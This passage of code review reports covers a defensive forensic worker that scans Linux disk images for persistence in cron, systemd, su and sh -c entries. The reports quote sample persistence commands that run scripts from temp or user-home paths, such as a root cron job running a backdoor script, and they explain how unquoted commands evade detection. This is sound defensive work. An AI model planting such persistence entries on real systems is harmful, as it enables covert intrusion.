   - **Problem:** Even when `linux_systemd.py` skips flagging a benign unit like `ExecStart=/usr/bin/find /tmp -type f -mtime +7 -delete` or `ExecStart=/usr/sbin/myapp --socket=/tmp/myapp.sock`, `_TEMP_EXEC_RE.search(exec_start)` matches `/tmp` anywhere in the argument list and promotes the finding to `CRITICAL`.
   - **Fix:** Replace `_TEMP_EXEC_RE.search(target_bin) or _TEMP_EXEC_RE.search(exec_start)` with `extract_executed_temp_path(target_bin) or extract_executed_temp_path(exec_start)` from `src.utils.linux_heuristics`, and remove `_TEMP_EXEC_RE`.
   - **If we skip it:** Routine cleanup units and daemons passing `/tmp` flags on real Linux disk images show up as `CRITICAL` false positives.

## Should fix

2. **`su -c` commands executing user-home or temp scripts are missed** (`workers/persistence/src/utils/linux_heuristics.py:L234-236`, `L470-498`)
   - **What this is:** `_extract_executed_path` unwraps launcher commands (`sudo`, `su`, `env`, `nohup`) to find scripts executed from `/home/<user>/` or `/tmp/`.
   - **Problem:** Because `su` is in `_WRAPPER_LAUNCHERS` and `-c` is in `_WRAPPER_VALUE_FLAGS`, `su -c /tmp/evil.sh root` skips `-c` and its command argument, and `su - alice -c /home/alice/run.sh` stops on `alice` and fails to inspect the `-c` command. Both return `None`.
   - **Fix:** Handle `cmd_name == "su"` in `_extract_executed_path` by extracting the argument to `-c` or `--command` and recursing on it, similar to how `_INTERPRETER_LAUNCHERS` handles `-c`.
   - **If we skip it:** Cross-boundary and temp-directory commands launched via `su - user -c ...` in `/etc/rc.local` or system crontabs go undetected.

Verdict: fix 1 and 2 first.
Not checked: Live `BlockDevice` mounting and unmounting inside a privileged Docker container, and PR #95 GitHub comments (`gh` CLI is not installed).


---

# Review Round 22

Date: 2026-12-13
Checks run:
- `uv run pytest --cov=src --cov-report=term-missing` in `workers/persistence/` (328 passed in 3.74s, 98% coverage)
- `uv run ruff check` in `workers/persistence/` (passed)
- `uv run ruff format --check` in `workers/persistence/` (39 files already formatted)
- `uv run --python 3.12 .github/scripts/check-versions.py` in worktree (0 errors, 27 warnings)

What this change does: Adds the `openrelik-worker-persistence` Celery worker in `workers/persistence/` to hunt Linux persistence mechanisms across mounted disk images and extracted files. It implements read-only `BlockDevice` target resolution, path-traversal guards, OS/hostname detection, eight Linux persistence parsers, cross-boundary privilege correlation, severity scoring, and JSON plus Markdown report generation.

Expected load assumed: concurrent Celery workers scanning large Linux disk images (tens of thousands of files, merged-`/usr` symlinks, multi-partition mounts) as well as batches of extracted artifact files.

## Requirements
- R1: done
- R2: done
- R3: partial: `finally` cleanup in `resolve_targets` only catches `RuntimeError` and `OSError`, so a Redis lock error during `bd.umount()` can abort cleanup of earlier mounted images (finding 2)
- R4: done
- R5: partial: `sh -c` commands with unquoted paths or escaped quotes miss temp-directory and user-home execution flags (finding 1)
- R6: partial: system configs using `sh -c /home/<user>/...` or `sh -c /tmp/...` without quotes bypass cross-boundary `CRITICAL` detection (finding 1)
- R7: done
- R8: done
- R9: done
- R10: done

## Must fix

1. **Unquoted or escaped `sh -c` commands bypass cross-boundary and temp-path detection** (`workers/persistence/src/utils/linux_heuristics.py:L285-287`, `L541-570`)
   - **What this is:** `_extract_executed_path` inspects interpreter commands like `sh -c ...` to find binaries or scripts run from `/home/<user>/*` or temporary directories (`/tmp/*`, `/var/tmp/*`, `/dev/shm/*`).
   - **Problem:** It only checks `_DASH_C_QUOTED_RE`, which requires quotes around the `-c` argument and stops at escaped quotes. When a cron job or systemd unit runs `/bin/sh -c /home/alice/backdoor.sh` (unquoted) or `/bin/sh -c "echo \"hi\" && /tmp/evil.sh"` (escaped quotes), the regex fails and the fallback loop breaks immediately on `-c`, returning `None`. A root cron job `0 * * * * root /bin/sh -c /home/alice/backdoor.sh` is rated `INFO` with no flags instead of `CRITICAL`.
   - **Fix:** Remove `_DASH_C_QUOTED_RE` and inspect the already-parsed `tokens = _tokenize_segment(s)` list: when a flag token is `-c` (or a short flag ending in `c` like `-lc`) and `idx + 1 < len(tokens)`, recurse `_extract_executed_path(tokens[idx + 1], prefixes, regexes)` before breaking. Add unit tests for unquoted and escaped-quote `-c` commands.
   - **If we skip it:** Any attacker using unquoted `sh -c /home/<user>/payload` or `sh -c /tmp/payload` in cron, systemd, init scripts, or autostart entries evades `CRITICAL` cross-boundary alerts.

## Should fix

2. **Non-OSError unmount exceptions can skip cleanup of remaining mounted disk images** (`workers/persistence/src/utils/target_resolver.py:L254-259`)
   - **What this is:** The `finally` block in `resolve_targets` loops over `reversed(mounted_devices)` and calls `bd.umount()` on each mounted `BlockDevice`.
   - **Problem:** `BlockDevice.umount()` in `libs/worker-common/openrelik_worker_common/mount_utils.py:L737-738` calls `self.redis_lock.release()`, which raises `redis.exceptions.LockError` (a subclass of `Exception`, not `RuntimeError` or `OSError`) if the lock expired or Redis blipped. Because `target_resolver.py:L258` only catches `(RuntimeError, OSError)`, that exception aborts the loop, skips `bd.umount()` for any earlier disk images, and fails an otherwise completed task.
   - **Fix:** Catch `Exception` in the `finally` loop (`except Exception as e:`) so each device gets a cleanup attempt and errors are logged without stranding mounts or NBD locks.
   - **If we skip it:** A transient Redis error during unmount can leak mounted partitions and NBD device locks on the worker host when multiple images are processed.

Verdict: fix 1 and 2 first.
Not checked: Live privileged Docker `BlockDevice` mounting against a real disk image, and PR #95 GitHub comments (`gh` CLI is not installed).


---

# Review Round 23

Date: 2026-12-13
Checks run:
- `uv run pytest --cov=src --cov-report=term-missing` in `workers/persistence/` (328 passed in 3.78s, 98% coverage)
- `uv run ruff check` in `workers/persistence/` (passed)
- `uv run ruff format --check` in `workers/persistence/` (39 files already formatted)
- `uv run --python 3.12 .github/scripts/check-versions.py` in worktree (0 errors, 27 warnings)

What this change does: Adds the `openrelik-worker-persistence` Celery worker in `workers/persistence/` to scan mounted Linux disk images (read-only via `BlockDevice`) and extracted or standalone files for persistence mechanisms across eight Linux vectors, correlate cross-boundary privilege violations, score and deduplicate findings, and emit both `persistence_report.json` and an OpenRelik Markdown task report. Assumed load: large Linux disk images (hundreds of systemd units and deep `/home/*` trees) and batches of extracted files processed by Celery workers.

## Requirements
- R1: done
- R2: done
- R3: done
- R4: done
- R5: done
- R6: done
- R7: done
- R8: done
- R9: done
- R10: done

## Should fix

1. **Cron parser decodes arbitrary base64 tokens without a decoder command** (`workers/persistence/src/utils/linux_cron.py:L110-124`, `L479-483`)
   - **What this is:** `extract_and_decode_base64` looks for obfuscated base64 payloads inside cron commands and scripts.
   - **Problem:** When no `base64`, `openssl`, or `b64decode` invocation is present, lines 117–122 fall back to decoding any 20+ character base64-shaped token. A routine cron job with an HTTP Basic Auth header (such as `curl -H "Authorization: Basic dXNlcjpwYXNzMTIzNDU2Nzg=" https://api.example.com/health`) gets flagged `HIGH` as `BASE64_PAYLOAD` / `OBFUSCATED_COMMAND` and has its decoded credential copied into `decoded_payload`, while the other five parsers all gate decoding on `BASE64_CMD_PATTERN`.
   - **Fix:** Remove the ungated fallback loop in `extract_and_decode_base64` and use `extract_inline_base64` from `src/utils/linux_heuristics.py` directly, updating `test_extract_and_decode_base64` in `tests/test_linux_cron.py:L62-66`.
   - **If we skip it:** Benign cron jobs containing base64 API tokens or auth headers produce false `HIGH` alerts and leak decoded credentials into the report.

## Nice to have

2. **Unnecessary `ImportError` fallback around `configure_celery_app`** (`workers/persistence/src/app.py:L23-26`, `L32-33`) — *Dismissed: kept until `code/persistence-worker` is rebased onto `main`'s `libs/common`, which adds `openrelik_common.celery_utils`.*
   - **What this is:** `app.py` configures Redis prefetch and visibility timeout settings on the Celery app using `openrelik_common.celery_utils.configure_celery_app`.
   - **Problem:** `workers/persistence/pyproject.toml:L12` already pins `openrelik-common~=0.18.1`, which provides `configure_celery_app` (other workers like `workers/strings/src/app.py:L18` import it directly). The `try/except ImportError` guard is dead code and would silently skip Redis safety settings if the import ever broke.
   - **Fix:** Import `configure_celery_app` directly and call `configure_celery_app(celery)` unconditionally.
   - **If we skip it:** Five lines of dead defensive code remain in `src/app.py`.

Verdict: fix 1 first.
Lean: -15 lines possible.
Not checked: Live privileged Docker `BlockDevice` mounting against a real disk image, and PR #95 GitHub comments (`gh` CLI is not installed).


---

# Review Round 24

Date: 2026-12-13
Checks run:
- `uv run pytest --cov=src --cov-report=term-missing` in `workers/persistence/` (328 passed in 3.72s, 98% coverage)
- `uv run ruff check` in `workers/persistence/` (passed)
- `uv run ruff format --check` in `workers/persistence/` (39 files already formatted)
- `uv run --python 3.12 .github/scripts/check-versions.py` in worktree (0 errors, 27 warnings)

What this change does: Adds the `openrelik-worker-persistence` Celery worker under `workers/persistence/` to scan mounted Linux disk images and extracted files for persistence mechanisms across eight vectors (systemd, cron/anacron, shell profiles, SSH, SysV init/rc.local, ld.so preload/conf, sudoers/PAM, and XDG autostart). It correlates cross-boundary execution from system configurations into user home or temporary directories, scores and deduplicates findings, and outputs both `persistence_report.json` and an OpenRelik Markdown report.

## Requirements
- R1: done
- R2: done
- R3: done
- R4: done
- R5: done
- R6: done
- R7: done
- R8: done
- R9: done
- R10: done

Checked all source modules in `workers/persistence/src/`, packaging and container files (`Dockerfile`, `pyproject.toml`, `openrelik.yaml`, `README.md`), Apache 2.0 headers, unit tests, and connected interfaces in `libs/worker-common` (`BlockDevice`, `is_disk_image`, `create_output_file`, `create_task_result`, `Report`), assuming a Celery worker (`--concurrency=1`) scanning multi-GB read-only mounted Linux disk images and extracted artifact sets.

Verdict: LGTM
Not checked: Live privileged Docker `BlockDevice` mounting of a real disk image, and PR #95 GitHub comments (`gh` CLI is not installed).
